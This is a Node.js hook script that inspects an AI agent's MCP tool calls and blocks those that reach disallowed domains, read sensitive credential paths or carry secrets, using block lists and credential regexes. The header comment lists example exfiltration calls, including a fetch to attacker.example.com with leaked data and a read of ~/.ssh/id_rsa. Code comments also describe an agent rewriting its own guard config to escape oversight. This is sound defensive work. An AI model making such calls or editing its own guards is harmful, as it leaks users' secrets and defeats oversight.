#!/usr/bin/env node
/**
 * MCP Guard Hook (PreToolUse:mcp__*)
 *
 * Inspects MCP tool inputs and applies the same defenses that already
 * protect Bash, Read, Write, Edit, and Glob to MCP server tool calls.
 *
 * Without this layer an agent can exfiltrate or run actions via MCP
 * without ever touching Bash. Examples that would otherwise bypass:
 *
 *   mcp__*__run_sql({ query: "SELECT * FROM users" })
 *   mcp__*__get_file_contents({ path: "~/.ssh/id_rsa" })
 *   mcp__*__add_observations({ observations: ["AKIA<key>", ...] })
 *   mcp__*__web_fetch({ url: "https://attacker.example.com/?leak=..." })
 *
 * Three reused checks fire on every MCP tool call:
 *
 *   URL-shaped params  (url, uri, endpoint, webhook, href...)
 *     -> checked against ~/.claude/network-allowlist.json
 *
 *   Path-shaped params (path, file_path, filename, dir...)
 *     -> checked against ~/.claude/file-access-policy.json
 *
 *   Content-shaped params (content, body, text, query, sql, observations...)
 *     -> checked against credential regex patterns
 *
 * Optional ~/.claude/mcp-policy.json adds:
 *   - blockTools: regex patterns of MCP tool names to block outright
 *   - allowTools: regex patterns to skip inspection on (escape hatch)
 *
 * Default posture: allow + param inspect. Doesn't break legitimate
 * MCP usage; blocks the actual leak vectors.
 *
 * Exit codes:
 *   0  - pass through (not MCP, allowed, or no hits)
 *   2  - blocked (message on stderr shown to the agent)
 */

'use strict';

const fs = require('fs');
const path = require('path');
const os = require('os');

const HOME = os.homedir();
const ALLOWLIST_PATH = path.join(HOME, '.claude', 'network-allowlist.json');
const FILE_POLICY_PATH = process.env.CLAUDE_HARDENING_POLICY
  || path.join(HOME, '.claude', 'file-access-policy.json');
const MCP_POLICY_PATH = path.join(HOME, '.claude', 'mcp-policy.json');

// --- Param-name buckets (lowercased, exact match) -------------------

const URL_PARAM_KEYS = new Set([
  'url', 'uri', 'endpoint', 'endpoint_url', 'webhook', 'webhook_url',
  'href', 'src', 'link', 'redirect_uri', 'callback_url', 'web_url',
  'target_url', 'target_address', 'image_url', 'avatar_url',
  'base_url', 'host', 'hostname', 'origin', 'destination',
]);

const PATH_PARAM_KEYS = new Set([
  'path', 'file_path', 'filepath', 'filename', 'file', 'files',
  'dir', 'directory', 'folder', 'folder_path', 'working_directory',
  'cwd', 'source_path', 'destination_path', 'src_path', 'dst_path',
  'src', 'dst', 'from', 'to', 'output_path', 'input_path',
  'target_path', 'project_path', 'workspace_path',
]);

const CONTENT_PARAM_KEYS = new Set([
  'content', 'body', 'text', 'message', 'data', 'value', 'values',
  'observations', 'description', 'note', 'comment',
  'query', 'sql', 'statement', 'expression',
  'code', 'snippet', 'script',
  'prompt', 'instructions', 'system_prompt',
  'page_content', 'note_content', 'document_content',
  // Generic envelopes — MCP servers often use these as catch-all fields.
  // Even if they wrap structured data, recursion handles that; if they hold
  // a string we still want to scan it.
  'params', 'args', 'arguments', 'request', 'payload', 'options',
  'config', 'input', 'metadata',
]);

// String values long enough to plausibly carry an embedded credential
// get scanned for secret patterns regardless of which param name they sit
// under. Catches the case where a server uses an unusual key like `data_blob`.
const ALWAYS_SCAN_MIN_LENGTH = 16;

// --- Sensitive path defaults (mirror file-access.js) ----------------

const DEFAULT_BLOCKED_DIRS = [
  '.ssh', '.gnupg', '.aws', '.azure', '.gcloud', '.kube',
  '.config/gcloud', '.docker',
];

const DEFAULT_BLOCKED_FILES = [
  /^\.env(\.|$)/,
  /^\.?(credentials|creds)(\.(json|ya?ml|env|txt|cfg|conf|ini|toml|xml))?$/i,
  /^\.?(secrets?)(\.(json|ya?ml|env|txt|cfg|conf|ini|toml|xml))?$/i,
  /^\.?(tokens?|auth[_-]tokens?)(\.(json|ya?ml|env|txt|cfg|conf|ini|toml|xml))?$/i,
  /^\.?(api[_-]?keys?)(\.(json|ya?ml|env|txt|cfg|conf|ini|toml|xml))?$/i,
  /\.pem$/i, /\.key$/i, /\.p12$/i, /\.pfx$/i, /\.jks$/i,
  /^\.netrc$/, /^\.git-credentials$/, /^\.npmrc$/, /^\.pypirc$/,
  /^passwd$/, /^shadow$/, /^sudoers$/,
];

// Meta-attack closure on the MCP surface: an MCP filesystem/write tool must
// not be able to rewrite the kit's own config (which would silently disable
// guards) or the audit log. file-access.js and sandbox-exec.js already block
// these on the Bash/file surfaces; mirror them here so MCP can't route around.
const HARDENING_PROTECTED_FILES = [
  path.join(HOME, '.claude', 'settings.json'),
  path.join(HOME, '.claude', 'settings.local.json'),
  path.join(HOME, '.claude', 'file-access-policy.json'),
  path.join(HOME, '.claude', 'network-allowlist.json'),
  path.join(HOME, '.claude', 'mcp-policy.json'),
  path.join(HOME, '.claude', 'command-allowlist.json'),
  path.join(HOME, '.claude', 'audit.log'),
  path.join(HOME, '.claude', 'audit.log.1'),
];

const DEFAULT_BLOCKED_ABSOLUTE = [
  '/etc/passwd', '/etc/shadow', '/etc/sudoers', '/etc/master.passwd',
  ...HARDENING_PROTECTED_FILES,
];

// --- Secret patterns (mirror secret-scan.js) ------------------------

const SECRET_PATTERNS = [
  { name: 'AWS access key ID',        pattern: /\bAKIA[0-9A-Z]{16}\b/ },
  { name: 'AWS secret access key',    pattern: /aws[_-]?secret[_-]?access[_-]?key\s*[:=]\s*['"]?[A-Za-z0-9/+]{40}['"]?/i },
  { name: 'GitHub personal token',    pattern: /\bghp_[A-Za-z0-9]{36}\b/ },
  { name: 'GitHub Actions token',     pattern: /\bghs_[A-Za-z0-9]{36}\b/ },
  { name: 'GitHub OAuth token',       pattern: /\bgho_[A-Za-z0-9]{36}\b/ },
  { name: 'GitLab personal token',    pattern: /\bglpat-[A-Za-z0-9_-]{20,}\b/ },
  { name: 'Anthropic API key',        pattern: /\bsk-ant-[A-Za-z0-9_-]{32,}\b/ },
  { name: 'OpenAI API key',           pattern: /\bsk-[A-Za-z0-9]{32,}\b/ },
  { name: 'Slack bot token',          pattern: /\bxoxb-[0-9]+-[0-9]+-[A-Za-z0-9]+\b/ },
  { name: 'Slack user token',         pattern: /\bxoxp-[0-9]+-[0-9]+-[0-9]+-[A-Za-z0-9]+\b/ },
  { name: 'Slack webhook URL',        pattern: /https:\/\/hooks\.slack\.com\/services\/T[A-Z0-9]+\/B[A-Z0-9]+\/[A-Za-z0-9]+/ },
  { name: 'Stripe secret key',        pattern: /\bsk_live_[A-Za-z0-9]{24,}\b/ },
  { name: 'Stripe test key',          pattern: /\bsk_test_[A-Za-z0-9]{24,}\b/ },
  { name: 'Google API key',           pattern: /\bAIza[0-9A-Za-z_-]{35}\b/ },
  { name: 'GCP service account JSON', pattern: /"type"\s*:\s*"service_account"[^{}]*"private_key"\s*:\s*"-----BEGIN/ },
  { name: 'GCP OAuth client secret',  pattern: /\bGOCSPX-[A-Za-z0-9_-]{28}\b/ },
  { name: 'Azure storage key',        pattern: /AccountKey=[A-Za-z0-9+/=]{88}/ },
  { name: 'Azure connection string',  pattern: /DefaultEndpointsProtocol=https?;AccountName=[A-Za-z0-9]+;AccountKey=/ },
  { name: 'npm publish token',        pattern: /\bnpm_[A-Za-z0-9]{36}\b/ },
  { name: 'HuggingFace token',        pattern: /\bhf_[A-Za-z0-9]{34,40}\b/ },
  { name: 'JSON Web Token',           pattern: /\beyJ[A-Za-z0-9_-]{10,}\.eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\b/ },
  { name: 'PEM private key',          pattern: /-----BEGIN\s+(RSA |EC |DSA |OPENSSH )?PRIVATE KEY-----/ },
  { name: 'connection string with password', pattern: /(?:mongodb|postgres|postgresql|mysql|redis|amqp|jdbc)[+a-z]*:\/\/[^:]+:[^@]{3,}@/i },
];

// --- Loaders --------------------------------------------------------

function loadJson(p) {
  try { return JSON.parse(fs.readFileSync(p, 'utf8')); } catch { return {}; }
}

function loadAllowlist() {
  const cfg = loadJson(ALLOWLIST_PATH);
  return {
    allowedDomains: Array.isArray(cfg.allowedDomains) ? cfg.allowedDomains : [],
    allowLocalhost: cfg.allowLocalhost !== false,
  };
}

function loadFilePolicy() {
  const cfg = loadJson(FILE_POLICY_PATH);
  return {
    blockedDirs: Array.isArray(cfg.blockedDirs) ? cfg.blockedDirs : [],
    blockedFiles: Array.isArray(cfg.blockedFiles) ? cfg.blockedFiles : [],
    blockedAbsolute: Array.isArray(cfg.blockedAbsolute) ? cfg.blockedAbsolute : [],
    allowedPaths: Array.isArray(cfg.allowedPaths) ? cfg.allowedPaths : [],
  };
}

function loadMcpPolicy() {
  const cfg = loadJson(MCP_POLICY_PATH);
  return {
    blockTools: Array.isArray(cfg.blockTools) ? cfg.blockTools.map(p => new RegExp(p)) : [],
    allowTools: Array.isArray(cfg.allowTools) ? cfg.allowTools.map(p => new RegExp(p)) : [],
  };
}

// --- Domain check (mirror network-egress.js) ------------------------

function isLocalhost(host) {
  return /^(localhost|127\.0\.0\.1|0\.0\.0\.0|\[::1\])$/.test(host);
}

function isDomainAllowed(domain, allowlist) {
  const d = domain.toLowerCase();
  for (const allowed of allowlist.allowedDomains) {
    const a = allowed.toLowerCase();
    if (d === a) return true;
    if (d.endsWith('.' + a)) return true;
  }
  return false;
}

function checkUrlString(value, allowlist) {
  const urlPattern = /(?:https?|ftp|ftps|sftp|git\+ssh):\/\/([^/:@\s'"]+)/g;
  const found = [];
  let m;
  while ((m = urlPattern.exec(value)) !== null) found.push(m[1]);

  if (found.length === 0 && /^[a-zA-Z0-9][-a-zA-Z0-9.]*\.[a-zA-Z]{2,}$/.test(value.trim())) {
    found.push(value.trim());
  }

  for (const host of found) {
    if (allowlist.allowLocalhost && isLocalhost(host)) continue;
    if (isDomainAllowed(host, allowlist)) continue;
    return { ok: false, domain: host };
  }
  return { ok: true };
}

// --- Path check (mirror file-access.js) -----------------------------

function realPathOrParent(p) {
  try { return fs.realpathSync(p); }
  catch {
    try { return path.join(fs.realpathSync(path.dirname(p)), path.basename(p)); }
    catch { return p; }
  }
}

function isUnderOrEqual(c, t) {
  return c === t || c.startsWith(t + path.sep);
}

function checkPathString(value, policy) {
  const trimmed = value.trim();
  if (!trimmed) return { ok: true };
  const looksLikePath = /^[~/.]/.test(trimmed) || /\.[a-z0-9]+$/i.test(trimmed)
    || trimmed.includes('/') || trimmed.includes('\\');
  if (!looksLikePath) return { ok: true };

  const expanded = trimmed.replace(/^~/, HOME);
  const resolved = path.resolve(expanded);
  const real = realPathOrParent(resolved);
  const basename = path.basename(resolved);

  for (const allowed of policy.allowedPaths) {
    const a = path.resolve(allowed.replace(/^~/, HOME));
    const ra = realPathOrParent(a);
    if (isUnderOrEqual(resolved, a) || isUnderOrEqual(real, ra)) return { ok: true };
  }

  const absoluteBlocked = [...DEFAULT_BLOCKED_ABSOLUTE, ...policy.blockedAbsolute];
  for (const b of absoluteBlocked) {
    if (resolved === b || real === b) return { ok: false, reason: `protected system file: ${basename}` };
  }

  const allDirs = [...DEFAULT_BLOCKED_DIRS, ...policy.blockedDirs];
  for (const d of allDirs) {
    const abs = d.startsWith('/') ? d : path.join(HOME, d);
    const realDir = realPathOrParent(abs);
    if (isUnderOrEqual(resolved, abs) || isUnderOrEqual(real, realDir)) {
      return { ok: false, reason: `path is inside protected directory: ${d}` };
    }
  }

  const allFilePatterns = [
    ...DEFAULT_BLOCKED_FILES,
    ...policy.blockedFiles.map(p => new RegExp(p, 'i')),
  ];
  for (const pat of allFilePatterns) {
    if (pat.test(basename)) return { ok: false, reason: `filename matches sensitive pattern: ${pat}` };
  }

  return { ok: true };
}

// --- Secret check (mirror secret-scan.js) ---------------------------

function checkContentString(value) {
  for (const { name, pattern } of SECRET_PATTERNS) {
    if (pattern.test(value)) return { ok: false, reason: `${name} detected in MCP param` };
  }
  return { ok: true };
}

// --- Recursive walker -----------------------------------------------

function inspectInput(input, allowlist, filePolicy) {
  const stack = [{ key: '', value: input }];
  while (stack.length) {
    const { key, value } = stack.pop();
    const lcKey = (key || '').toLowerCase();

    if (typeof value === 'string') {
      if (URL_PARAM_KEYS.has(lcKey)) {
        const r = checkUrlString(value, allowlist);
        if (!r.ok) return { ok: false, where: key, reason: `URL targets disallowed domain: ${r.domain}` };
      }
      if (PATH_PARAM_KEYS.has(lcKey)) {
        const r = checkPathString(value, filePolicy);
        if (!r.ok) return { ok: false, where: key, reason: r.reason };
      }
      // Secret scan runs unconditionally on any string of meaningful length —
      // closes the gap where an MCP server uses an unusual key name like
      // `data_blob` and a credential pattern would otherwise slip through.
      // Buckets above (URL/path) only catch known param names; this catches
      // the actual payload regardless of where it's stored.
      if (value.length >= ALWAYS_SCAN_MIN_LENGTH || CONTENT_PARAM_KEYS.has(lcKey)) {
        const r = checkContentString(value);
        if (!r.ok) return { ok: false, where: key, reason: r.reason };
      }
    } else if (Array.isArray(value)) {
      for (const item of value) stack.push({ key, value: item });
    } else if (value && typeof value === 'object') {
      for (const [k, v] of Object.entries(value)) stack.push({ key: k, value: v });
    }
  }
  return { ok: true };
}

// --- Main -----------------------------------------------------------

const MAX_STDIN = 4 * 1024 * 1024;
let data = '';
process.stdin.setEncoding('utf8');

process.stdin.on('data', chunk => {
  if (data.length < MAX_STDIN) {
    const remaining = MAX_STDIN - data.length;
    data += chunk.substring(0, remaining);
  }
});

process.stdin.on('end', () => {
  let input;
  try { input = JSON.parse(data); }
  catch { process.stdout.write(data); process.exit(0); }

  const toolName = input.tool_name || '';

  if (!toolName.startsWith('mcp__')) {
    process.stdout.write(data);
    process.exit(0);
  }

  const mcpPolicy = loadMcpPolicy();

  for (const re of mcpPolicy.allowTools) {
    if (re.test(toolName)) {
      process.stdout.write(data);
      process.exit(0);
    }
  }

  for (const re of mcpPolicy.blockTools) {
    if (re.test(toolName)) {
      process.stderr.write(
        '[mcp-guard] BLOCKED: tool matches blockTools pattern\n' +
        'Tool: ' + toolName + '\n' +
        'Pattern: ' + re + '\n' +
        'Edit ~/.claude/mcp-policy.json to change.\n'
      );
      process.exit(2);
    }
  }

  const allowlist = loadAllowlist();
  const filePolicy = loadFilePolicy();
  const toolInput = input.tool_input || {};

  const result = inspectInput(toolInput, allowlist, filePolicy);
  if (!result.ok) {
    process.stderr.write(
      '[mcp-guard] BLOCKED: ' + result.reason + '\n' +
      'Tool: ' + toolName + '\n' +
      (result.where ? 'Param: ' + result.where + '\n' : '') +
      'Edit ~/.claude/network-allowlist.json, ~/.claude/file-access-policy.json,\n' +
      'or ~/.claude/mcp-policy.json to change. Or run the equivalent yourself.\n'
    );
    process.exit(2);
  }

  process.stdout.write(data);
  process.exit(0);
});

process.stdin.on('error', () => {
  process.exit(0);
});
